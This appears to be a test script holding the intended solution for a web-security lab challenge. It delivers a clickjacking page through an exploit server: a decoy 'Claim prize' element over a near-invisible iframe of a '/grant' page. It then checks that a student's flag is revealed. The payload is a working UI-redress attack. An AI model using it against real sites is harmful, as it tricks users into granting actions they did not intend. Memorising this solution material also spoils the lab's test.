import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await deliver(
    c,
    '<div style="position:absolute;left:150px;top:300px">Claim prize</div><iframe sandbox="allow-forms allow-scripts" src="https://app.northwind.example/grant" style="position:absolute;left:80px;top:-260px;width:600px;height:800px;opacity:0.01;z-index:2"></iframe>',
  );
  const r = await c.get('/objective');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
